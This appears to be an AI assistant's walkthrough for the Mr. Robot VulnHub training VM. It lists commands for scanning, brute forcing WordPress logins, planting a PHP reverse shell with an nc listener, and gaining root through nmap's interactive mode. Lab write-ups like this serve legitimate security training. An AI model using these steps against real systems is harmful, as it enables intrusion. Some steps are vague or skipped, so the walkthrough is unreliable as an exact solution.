Here’s a **crash course to pwn the Mr. Robot VulnHub VM**, assuming you have basic Kali Linux or Parrot OS skills. Let’s go step-by-step—from scanning to rooting the box—with key tools and commands.

---

## 🛠️ What You'll Need:
- A **Kali Linux VM** (or similar) on the same network
- The **Mr. Robot VM** (download from VulnHub)
- Basic knowledge of Linux, web hacking, and file permissions

---

## 💣 Step-by-Step Crash Course:

### 🔎 1. Find the Target
```bash
netdiscover -r 192.168.0.0/24
# OR
nmap -sn 192.168.0.0/24
```

Once you get the IP (e.g., `192.168.0.105`), move on.

---

### 🌐 2. Scan for Open Ports
```bash
nmap -sC -sV -T4 -Pn 192.168.0.105
```
Expected:
- 80/tcp (HTTP)
- Possibly 443 (HTTPS)

---

### 🕵️ 3. Check the Website
Go to `http://192.168.0.105` in a browser.
- It's themed like **fsociety**
- View Page Source (there's a *clue* to `robots.txt`)

---

### 🤖 4. Check `robots.txt`
```bash
curl http://192.168.0.105/robots.txt
```

You’ll find:
- `/key-1-of-3.txt` (flag 1!)
- `/fsocity.dic` (wordlist)

---

### 📂 5. Directory Brute Force
Use the fsocity.dic to find hidden pages:
```bash
gobuster dir -u http://192.168.0.105 -w fsocity.dic -x php,txt,html
```

Eventually, you'll discover **a login page** (`/wp-login.php`) — it’s a WordPress site.

---

### 🔓 6. Brute Force Login
```bash
wpscan --url http://192.168.0.105 --passwords fsocity.dic --usernames admin --disable-tls-checks
```

Eventually you get a hit: something like `admin: Elliot`.

---

### 🧠 7. WordPress Access → Reverse Shell
Log into WordPress:
- Navigate to Appearance → Editor
- Edit `404.php` and inject a PHP reverse shell from [[Pentestmonkey](https://pentestmonkey.net/tools/web-shells/php-reverse-shell)](https://pentestmonkey.net/tools/web-shells/php-reverse-shell)

Set up your listener:
```bash
nc -lvnp 4444
```

Then go to:
```
http://192.168.0.105/wp-content/themes/twentyfifteen/404.php
```

You should get a reverse shell.

---

### ⬆️ 8. Privilege Escalation
Stabilize shell:
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
CTRL+Z → `stty raw -echo; fg` → ENTER

export TERM=xterm
```

Find the `key-2-of-3.txt` (likely in `home/robot` but you can't read it yet).

Check for:
```bash
sudo -l
```

If not helpful, upload **LinPEAS** or **pspy** to enumerate.

Eventually, you’ll find a `nmap` binary that has interactive mode:
```bash
nmap --interactive
```
Then:
```bash
!sh
```

Now you're root. Grab `key-3-of-3.txt`.

---

## 🎉 Done! You Got Root.

Flags:
- ✅ `key-1-of-3.txt` (robots.txt)
- ✅ `key-2-of-3.txt` (robot’s home)
- ✅ `key-3-of-3.txt` (root’s home)

---

If you want, I can give you all the exact shell commands as a script or cheat sheet too. Want that?